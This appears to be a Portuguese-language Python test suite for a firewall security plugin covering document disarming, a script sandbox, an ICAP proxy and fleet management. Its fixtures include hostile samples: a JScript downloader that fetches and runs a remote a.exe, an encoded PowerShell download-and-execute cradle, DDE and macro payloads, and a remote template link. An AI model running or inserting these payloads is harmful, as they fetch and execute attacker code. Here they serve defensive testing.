"""Testes da limpeza de documentos, da sandbox, do assistente, do QUIC e da gestão central."""
import base64
import io
import json
import os
import random
import re
import socket
import sys
import tempfile
import threading
import time
import unittest
import zipfile
import xml.etree.ElementTree as ET
import zlib
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), '../plugins/security/panthera/src/opnsense/scripts/panthera'))
import panthera_icap  # noqa: E402
from lib import assistente, banco, cdr, frota, jscript, regras, sandbox  # noqa: E402
from lib.config import Config  # noqa: E402

PC, FORA = '192.168.1.10', '203.0.113.7'


def config(miolo=''):
    return Config(ET.fromstring('<opnsense><interfaces><lan><ipaddr>192.168.1.1</ipaddr></lan></interfaces><OPNsense><Panthera><geral><ligado>1</ligado></geral>%s</Panthera></OPNsense></opnsense>' % miolo))


def pdf(ativo, compactado=False):
    """PDF pequeno, com ou sem script ao abrir. Compactado: os objetos vão dentro de outro, como fazem os programas atuais."""
    raiz = b'<< /Type /Catalog /Pages 2 0 R %s >>' % (b'/OpenAction << /S /J#61vaScript /JS (app.alert\\(1\\)) >>' if ativo else b'')
    corpos = {1: raiz, 2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>', 3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 99 99] /Contents 4 0 R >>'}
    texto = b'BT /F1 9 Tf (Texto que fica) Tj ET'
    saida = b'%PDF-1.7\n'
    if compactado:
        miolo, indice = b'', b''
        for n, c in corpos.items():
            indice += b'%d %d ' % (n, len(miolo))
            miolo += c + b'\n'
        z = zlib.compress(indice + miolo)
        saida += b'9 0 obj\n<< /Type /ObjStm /N 3 /First %d /Filter /FlateDecode /Length %d >>\nstream\n%s\nendstream\nendobj\n' % (len(indice), len(z), z)
    else:
        saida += b''.join(b'%d 0 obj\n%s\nendobj\n' % i for i in corpos.items())
    return saida + b'4 0 obj\n<< /Length %d >>\nstream\n%s\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%%%EOF\n' % (len(texto), texto)


def office(partes):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for nome, corpo in {'[Content_Types].xml': '<Types></Types>', **partes}.items():
            z.writestr(nome, corpo)
    return b.getvalue()


def relacoes(tipo, alvo):
    return '<Relationships><Relationship Id="r1" Type="http://x/%s" Target="%s" TargetMode="External"/></Relationships>' % (tipo, alvo)


class Limpeza(unittest.TestCase):
    def test_pdf(self):
        for compactado in (False, True):
            limpo = pdf(False, compactado)
            self.assertEqual(cdr.limpar(limpo), (limpo, []))
            novo, saiu = cdr.limpar(pdf(True, compactado))
            self.assertEqual(saiu, ['ação ao abrir', 'JavaScript'])
            self.assertNotIn(b'aScript', novo)
            self.assertIn(b'Texto que fica', novo)
            for n, posicao in re.findall(rb'(?m)^(\d{10}) 00000 n', novo) and [(int(m[1]), m.start()) for m in re.finditer(rb'(?m)^(\d+) 0 obj', novo)]:
                self.assertIn(b'%010d 00000 n' % posicao, novo)

    def test_pdf_protegido_nao_passa_por_limpo(self):
        with self.assertRaises(cdr.NaoDeu):
            cdr.limpar(pdf(True).replace(b'/Root 1 0 R', b'/Root 1 0 R /Encrypt 8 0 R'))

    def test_office(self):
        novo, saiu = cdr.limpar(office({'word/document.xml': '<w:t>fica</w:t><w:instrText>DD</w:instrText><w:instrText>E cmd</w:instrText>', 'word/vbaProject.bin': 'macro',
                                        'word/embeddings/oleObject1.bin': 'MZ', 'word/_rels/settings.xml.rels': relacoes('attachedTemplate', 'http://203.0.113.9/m.dotm')}))
        self.assertEqual(set(saiu), {'comando DDE', 'macro', 'objeto embutido', 'modelo externo'})
        z = zipfile.ZipFile(io.BytesIO(novo))
        self.assertNotIn('word/vbaProject.bin', z.namelist())
        self.assertEqual(z.read('word/embeddings/oleObject1.bin'), b'')
        self.assertIn(b'fica', z.read('word/document.xml'))
        self.assertNotIn(b'203.0.113.9', z.read('word/_rels/settings.xml.rels'))

    def test_link_comum_fica(self):
        d = office({'word/_rels/document.xml.rels': relacoes('hyperlink', 'https://www.gov.br/')})
        self.assertEqual(cdr.limpar(d), (d, []))
        self.assertEqual(cdr.limpar(office({'word/_rels/document.xml.rels': relacoes('hyperlink', 'ms-msdt:/id')}))[1], ['link para programa ou arquivo'])

    def test_arquivo_estragado_nunca_derruba(self):
        sorte = random.Random(1)
        base = [pdf(True, True), pdf(True), office({'word/vbaProject.bin': 'm' * 300, 'word/document.xml': '<a/>'})]
        for _ in range(600):
            d = bytearray(sorte.choice(base))
            for _ in range(sorte.randint(1, 20)):
                d[sorte.randrange(len(d))] = sorte.randrange(256)
            try:
                cdr.limpar(bytes(d[:sorte.randrange(len(d))] if sorte.random() < 0.3 else d))
            except cdr.NaoDeu:
                pass

    def test_partes_repetidas(self):
        b = io.BytesIO(office({'word/a.xml': '1'}))
        with zipfile.ZipFile(b, 'a') as z:
            z.writestr('WORD/A.xml', '2')
        with self.assertRaises(cdr.NaoDeu):
            cdr.limpar(b.getvalue())

    def test_rtf(self):
        novo, saiu = cdr.limpar(b'{\\rtf1 fica {\\object\\objemb{\\*\\objdata ' + b'0105' * 80 + b'}}}')
        self.assertEqual(saiu, ['objeto embutido'])
        self.assertIn(b'fica', novo)
        self.assertNotIn(b'objdata', novo)


class Sandbox(unittest.TestCase):
    def conta(self, codigo):
        return jscript.texto(jscript.Maquina().rodar(codigo))

    def test_linguagem(self):
        for codigo, certo in [("1+2*3**2", '19'), ("'a'+1+2", 'a12'), ("(![]+[])[+!+[]]", 'a'), ("[]['filter']['constructor']('return 7')()", '7'), ("-1>>>0", '4294967295'),
                              ("function F(a){this.a=a}F.prototype.g=function(){return this.a};new F(5).g()", '5'), ("'abcabc'.replace(/b(c)/g,function(m,g){return g.toUpperCase()})", 'aCaC'),
                              ("x:for(var i=0;i<3;i++){for(;;){continue x}}i", '3'), ("`a${1+1}b`", 'a2b'), ("((a,b=2)=>a+b)(1)", '3')]:
            self.assertEqual(self.conta(codigo), certo, codigo)

    def roda(self, codigo, nome):
        r = sandbox.examinar(codigo.encode(), nome)
        return r['nota'], dict(reversed(r['acoes']))

    def test_baixador(self):
        nota, acoes = self.roda('var s=new ActiveXObject("WScr"+"ipt.Shell"),x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","htt"+"p://203.0.113.9/a.exe",false);x.send();'
                                'var a=new ActiveXObject("ADODB.Stream");a.Open();a.Write(x.ResponseBody);var p=s.ExpandEnvironmentStrings("%TEMP%")+"\\\\a.exe";a.SaveToFile(p,2);s.Run(p)', 'nota.js')
        self.assertGreaterEqual(nota, 90)
        self.assertEqual(acoes['acessa'], 'GET http://203.0.113.9/a.exe')
        self.assertTrue(acoes['grava'].endswith(r'\a.exe') and acoes['executa'] == acoes['grava'])

    def test_powershell_em_camadas(self):
        dentro = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/p')".encode('utf-16-le')).decode()
        nota, acoes = self.roda('power`shell -w hidden -enc ' + dentro, 'a.bat')
        self.assertGreaterEqual(nota, 90)
        self.assertEqual(acoes['acessa'], 'http://203.0.113.9/p')

    def test_script_de_trabalho_nao_e_ameaca(self):
        for nome, codigo in [('copia.bat', 'xcopy C:\\dados D:\\copia /E /Y'), ('limpa.ps1', 'Get-ChildItem C:\\Logs | Remove-Item'), ('site.js', "window.onload=function(){document.title='x'}")]:
            self.assertLess(self.roda(codigo, nome)[0], 60, nome)

    def test_laco_sem_fim(self):
        inicio = time.monotonic()
        self.assertIn('interrompido', sandbox.examinar(b"new ActiveXObject('x');while(1){}", 'a.js', 1)['aviso'])
        self.assertLess(time.monotonic() - inicio, 5)

    def test_nada_do_python_vaza(self):
        for codigo in ("''.__class__", "[].__class__", "Math.floor.fn", "(function(){}).escopo", "new ActiveXObject('x').diario.acoes"):
            try:
                self.assertIn(self.conta('var ActiveXObject=Object;' + codigo), ('undefined',), codigo)
            except jscript.Lancado:
                pass


class Icap(unittest.TestCase):
    def setUp(self):
        self.pasta = tempfile.TemporaryDirectory()
        self.addCleanup(self.pasta.cleanup)
        alvo = mock.patch.object(panthera_icap, 'ENTRADA', self.pasta.name + '/e')
        alvo.start()
        self.addCleanup(alvo.stop)
        panthera_icap.Conversa.cfg = config('<limpeza><ligado>1</ligado></limpeza><malware><ligado>1</ligado><sandbox>0</sandbox></malware>')
        self.servidor = panthera_icap.Servidor(('127.0.0.1', 0), panthera_icap.Conversa)
        threading.Thread(target=self.servidor.serve_forever, daemon=True).start()
        self.addCleanup(self.servidor.server_close)
        self.addCleanup(self.servidor.shutdown)

    def pedir(self, corpo, nome='a.pdf', tipo='application/pdf'):
        req = ('GET http://exemplo.com/%s HTTP/1.1\r\nHost: exemplo.com\r\n\r\n' % nome).encode()
        res = ('HTTP/1.1 200 OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nETag: "1"\r\n\r\n' % (tipo, len(corpo))).encode()
        previa, resto = corpo[:4096], corpo[4096:]
        pedaco = lambda d: b'%x\r\n' % len(d) + d + b'\r\n' if d else b''  # noqa: E731
        with socket.create_connection(self.servidor.server_address, 5) as s:
            s.sendall(('RESPMOD icap://x/resposta ICAP/1.0\r\nHost: x\r\nX-Client-IP: %s\r\nAllow: 204\r\nPreview: 4096\r\nEncapsulated: req-hdr=0, res-hdr=%d, res-body=%d\r\n\r\n'
                       % (PC, len(req), len(req) + len(res))).encode() + req + res + pedaco(previa) + (b'0\r\n\r\n' if resto else b'0; ieof\r\n\r\n'))
            f = s.makefile('rb')
            linha = f.readline()
            if b'100' in linha:
                f.readline()
                s.sendall(pedaco(resto) + b'0\r\n\r\n')
                linha = f.readline()
            if b'204' in linha:
                return 204, b'', b''
            encapsulado = b''
            while (l := f.readline()) != b'\r\n':
                encapsulado = l if l.lower().startswith(b'encapsulated') else encapsulado
            cab = f.read(int(re.search(rb'res-body=(\d+)', encapsulado)[1]))
            corpo = b''
            while (n := int(f.readline(), 16)):
                corpo += f.read(n)
                f.readline()
            return 200, cab, corpo

    def registros(self):
        saida = []
        for n in sorted(os.listdir(panthera_icap.ENTRADA)):
            with open(os.path.join(panthera_icap.ENTRADA, n), encoding='utf-8') as f:
                saida.append(json.load(f))
        return saida

    def test_limpa_e_acerta_o_tamanho(self):
        for enchimento in (b'', b'%' + b'x' * 9000 + b'\n'):
            codigo, cab, corpo = self.pedir(pdf(True).replace(b'%PDF-1.7\n', b'%PDF-1.7\n' + enchimento))
            self.assertEqual(codigo, 200)
            self.assertIn(b'Content-Length: %d\r\n' % len(corpo), cab)
            self.assertNotIn(b'ETag', cab)
            self.assertNotIn(b'OpenAction', corpo)
        self.assertEqual((self.registros()[0]['veredito'], self.registros()[0]['cliente']), ('desarmado', PC))

    def test_documento_limpo_e_pagina_passam_iguais(self):
        self.assertEqual(self.pedir(pdf(False))[0], 204)
        self.assertEqual(self.pedir(b'<html>' + b'a' * 9000, 'index.html', 'text/html')[0], 204)

    def test_barra_malicioso(self):
        codigo, cab, corpo = self.pedir(('X5O!P%@AP[4\\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*').encode(), 'x.exe', 'application/octet-stream')
        self.assertIn(b'403', cab)
        self.assertIn('não foi entregue', corpo.decode())

    def test_falha_ao_anotar_nao_entrega_o_original(self):
        with mock.patch.object(panthera_icap, 'avisar', mock.Mock(side_effect=PermissionError('x'))):
            codigo, _, corpo = self.pedir(pdf(True))
        self.assertEqual(codigo, 200)
        self.assertNotIn(b'OpenAction', corpo)


class Assistente(unittest.TestCase):
    def setUp(self):
        self.db = banco.abrir(':memory:')
        agora = time.time()
        hora = int(agora // 3600)
        self.db.execute("INSERT INTO ativo (ip, nome, primeiro, ultimo, tipo) VALUES (?, 'recepcao', ?, ?, 'Computador')", (PC, agora - 9e5, agora))
        self.db.execute("INSERT INTO nome VALUES (?, ?, 'www.youtube.com', 'tls', ?, 7)", (hora, PC, FORA))
        self.db.execute("INSERT INTO conversa VALUES (?, ?, ?, 443, 'TCP', 'tls', 3, 2000, 5000000)", (hora, PC, FORA))
        self.cfg = config()

    def falar(self, texto, cfg=None):
        return assistente.perguntar(self.db, cfg or self.cfg, texto)

    def test_perguntas(self):
        for pergunta, parte in [('Quem acessou o YouTube hoje?', 'recepcao'), ('quem mais usou a internet essa semana', '5 MB'), ('Tem algum incidente?', 'Nenhum incidente'), ('o que a recepção fez hoje', 'youtube'),
                                ('Como está a rede?', 'nota de segurança'), ('o que é beacon?', 'intervalos regulares'), ('o que está bloqueado', 'Nada está'), ('baixaram algum vírus?', 'Nenhum arquivo'),
                                ('quem falou com 203.0.113.7', 'recepcao'), ('o que devo corrigir primeiro', 'nota é'),
                                ('o que aconteceu hoje?', 'nota de segurança'), ('quais arquivos foram bloqueados?', 'Nenhum arquivo')]:
            self.assertIn(parte.lower(), json.dumps(self.falar(pergunta), ensure_ascii=False).lower(), pergunta)

    def test_acao_so_e_proposta(self):
        r = self.falar('isole o computador da recepção')
        self.assertEqual(r['acoes'], [['quarentena', PC, 'Isolar ' + PC]])
        self.assertEqual(self.db.execute('SELECT count(*) FROM acao').fetchone()[0], 0)
        self.assertNotIn('acoes', self.falar('bloqueie 192.168.1.1'))
        self.assertEqual(self.falar('bloqueia o 203.0.113.7')['acoes'][0][0], 'bloqueio')
        self.assertNotIn('quarentena', json.dumps(self.falar('por que a recepção está isolada?')))

    def test_fora_do_assunto(self):
        self.assertIn('exemplos', self.falar('qual a capital da França'))
        cfg = config('<assistente><ligado>1</ligado><url>http://127.0.0.1:1</url><modelo>m</modelo></assistente>')
        self.assertIn('não respondeu', self.falar('qual a capital da França', cfg)['texto'])


class Quic(unittest.TestCase):
    def test_regra(self):
        self.assertNotIn('9101200', regras.gerar(config()))
        cfg = config()
        cfg.quic = 'bloquear'
        self.assertEqual(regras.gerar(cfg).count('drop udp'), 2)


class Frota(unittest.TestCase):
    F = {'uuid': 'u', 'nome': 'filial', 'url': 'https://192.0.2.1', 'chave': 'c', 'segredo': 's'}

    def test_so_https(self):
        with self.assertRaises(frota.Falha):
            frota.pedir({**self.F, 'url': 'http://192.0.2.1'}, 'x')

    def test_quem_nao_responde_mostra_a_ultima_vez(self):
        db, cfg = banco.abrir(':memory:'), config()
        cfg.frota = [self.F]
        respostas = {'panthera/central/resumo': {'ligado': True, 'rodando': True}, 'panthera/central/postura': {'nota': 70, 'conceito': 'C'},
                     'panthera/central/incidentes': {'incidentes': [{'id': 1, 'ip': PC, 'risco': 90, 'titulo': 't'}]}, 'diagnostics/system/system_information': {'versions': ['OPNsense 26.7']}}
        with mock.patch.object(frota, 'pedir', lambda f, c, *a: respostas[c]):
            r = frota.situacao(db, cfg)['firewalls'][0]
        self.assertEqual((r['ok'], r['graves'], r['nota']), (True, 1, 70))
        with mock.patch.object(frota, 'pedir', mock.Mock(side_effect=frota.Falha('Sem resposta.'))):
            r = frota.situacao(db, cfg)['firewalls'][0]
        self.assertFalse(r['ok'])
        self.assertTrue(r['visto'])


if __name__ == '__main__':
    unittest.main()
